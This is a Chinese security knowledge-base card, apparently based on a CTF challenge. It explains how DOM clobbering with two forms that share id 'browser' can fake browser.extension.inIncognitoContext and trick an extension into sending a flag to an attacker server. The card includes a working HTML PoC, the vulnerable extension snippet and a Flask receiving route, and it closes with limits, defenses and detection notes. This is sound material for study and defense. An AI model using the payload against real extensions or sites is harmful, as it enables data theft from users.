---
id: web-generic-xss-dom-clobbering-browser-extension-incognito-check
title: DOM Clobbering 伪造浏览器扩展的 browser.extension.inIncognitoContext 检查：让扩展误判隐身模式并执行特权分支外带 flag
type: scenario
domain: web
path: web/generic/xss
technique: dom-clobbering-extension-incognito-context-check
tags:
- web
- xss
- dom-clobbering
- browser-extension
- incognito
- named-property
- ctf
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1032
  verified_at: '2026-12-10T07:40:33+08:00'
  notes: 已对照原文 are-you-incognito 一节与图19/20核对：扩展代码为 if (browser.extension.inIncognitoContext) { fetch(/flag, {method:POST, body:fake{dummy}}) } else console.log(No flag for you!)；卡片 PoC 的两个 form（id=browser name=runtime；id=browser name=extension 内含 input name=inIncognitoContext）与原文逐字一致，利用双 id 形成 HTMLCollection 再以 name 嵌套命中的原理正确；攻击者 Flask /flag 接收 body 的复现方式与原文一致。卡片已正确注明边界：标准 Chrome 扩展 content script 隔离世界下页面 DOM Clobbering 不可见，成立依赖扩展在页面上下文读取，CTF 即如此。dedup 与 window-name-collision、window-globals-config-exfil 等为 related 非同链。未验证点：未搭建扩展与 bot 实测；img20 外带日志未复看。无 sources/source_url。
url: /docs/web/generic/xss/web-generic-xss-dom-clobbering-browser-extension-incognito-check/
draft: false
kb_aliases:
- DOM Clobbering 绕过扩展检查
- browser.extension.inIncognitoContext
- 表单嵌套命名属性劫持全局
- 扩展隐身模式判断绕过
- form id browser name extension
- HTMLCollection 命名属性
---

## 一句话结论

当浏览器扩展（或页面内联脚本）用 `browser.extension.inIncognitoContext` 这类**嵌套全局属性**判断是否隐身模式，并在为真时执行"访问 /flag/携带敏感数据"的特权分支时，攻击者页面可用 DOM Clobbering 构造 `<form id="browser" name="runtime"></form>` 与 `<form id="browser" name="extension"><input name="inIncognitoContext" value="true"></form>`，让 `browser.extension.inIncognitoContext` 解析到攻击者元素（真值），诱使扩展走特权分支把 flag 发到攻击者服务器。

## 原理

- DOM Clobbering 基础：带 `id`/`name` 的 HTML 元素会成为 `window` 上的命名属性；同名多个元素时 `window.<name>` 变成 HTMLCollection，且可通过元素的 `name` 属性继续做嵌套命名访问。
- 本例两层构造：两个 `id="browser"` 的 form 让 `window.browser` 成为 HTMLCollection；`browser.extension` 通过集合的命名访问取到 `name="extension"` 的 form；该 form 内 `name="inIncognitoContext"` 的 input 使 `browser.extension.inIncognitoContext` 返回该 input 元素（对象，真值），`if (...)` 条件成立。
- 扩展代码在**页面上下文/可被页面 DOM 影响的环境**读取这些全局时，判断依据从浏览器 API 变成了攻击者 DOM；于是本应在普通窗口不执行的分支被执行。
- 影响的本质不是 XSS 本身，而是"安全决策依赖可被页面 DOM 覆盖的全局对象"：扩展把可信 API 命名空间暴露在可污染的作用域里，或用页面脚本桥接调用。
- 原文 Challenge 中该分支会 `fetch('/flag', {method:'POST', body: flag})`，页面只要在攻击者 origin 下加载，就能收到扩展带出的 flag（本地复现日志显示收到 POST /flag 与 body）。

## 触发条件

- 浏览器扩展/宿主脚本的隐身模式等安全判断读取 `browser.*`/`chrome.*` 或自定义全局，且该读取发生在页面可影响的作用域（content script 注入页面世界、扩展通过页面脚本桥接、或扩展 API 对象本身被页面命名空间遮蔽）；
- 页面 HTML 未被净化或允许 `form`/`input` 等带 id/name 的元素（DOMPurify 默认也允许 form/input 的 id/name）；
- 特权分支的执行结果（请求、数据）能被攻击者页面/服务器观测；
- bot 环境会加载该扩展并访问攻击者页面（如 CTF 的 report 机器人）。

## 利用步骤

1. 阅读扩展源码/行为，找到类似 `if (browser.extension.inIncognitoContext) { fetch('/flag', ...) }` 的判断与特权分支。
2. 在攻击者页面构造 DOM Clobbering：先用 `id="browser"` 的 form 占住第一层，再在同 id 集合里放 `name="extension"` 的 form，内部放 `name="inIncognitoContext"` 的 input（value 任意，存在即真值）。
3. 将页面托管到攻击者服务器，提交给 bot/report 接口触发访问；扩展读取 `browser.extension.inIncognitoContext` 得到元素对象，条件为真。
4. 扩展执行 `fetch('/flag', ...)` 等特权请求，请求落到攻击者 origin 的 /flag 路由，服务器记录 body/请求内容拿到 flag。

## PoC

```html
<!DOCTYPE html>
<html>
<body>
<form id="browser" name="runtime"></form>
<form id="browser" name="extension">
  <input name="inIncognitoContext" value="true">
</form>
</body>
</html>
```

```javascript
// 扩展侧（原文片段）：条件被 DOM Clobbering 变为真值后执行
if (browser.extension.inIncognitoContext) {
  fetch('/flag', { method: 'POST', body: '<flag>' });
} else {
  console.log('No flag for you!');
}
```

```python
# 攻击者服务器接收扩展带出的数据（原文 Flask 路由）
@app.route('/flag', methods=['POST'])
def flag():
    body = request.data.decode('utf-8')
    print(body)          # 原文本地复现日志：收到 fake{dummy}
    return jsonify({'status': 'flag', 'data': body}), 200
```

## 变体与关联

- 平铺全局的 DOM Clobbering（`<a id="AUTO_SHARE">`、`<form id="CONFIG_PATH">`）让脚本把 cookie 发到攻击者路径，见关联卡；本卡是**两层嵌套命名属性**劫持扩展 API 对象 `browser.extension.*`。
- 变体：`window.name` 冲突、HTMLCollection 迭代器覆盖、库配置对象 gadget；可结合 DOMPurify 允许的 `id`/`name` 在存储型场景复用。
- 边界：标准 Chrome 扩展的 content script 运行在隔离世界，页面 DOM Clobbering 通常不可见；本卡成立依赖扩展/脚本在页面上下文读取该属性（CTF 环境即如此），真实目标需先确认执行世界与桥接方式。

## 检测与防御

- 防御：扩展的安全判断不要读可被页面 DOM 污染的全局，改用扩展 API 的受保护对象并在隔离世界执行；页面与扩展桥接时对消息来源/上下文做校验；对允许用户 HTML 的页面禁用 `form`/`input` 的 id/name 或做净化。
- 检测：页面出现与扩展 API 命名空间同名的 form/input（`browser`、`chrome`、`extension`、`inIncognitoContext`）；扩展在非隐身窗口执行特权请求的日志。
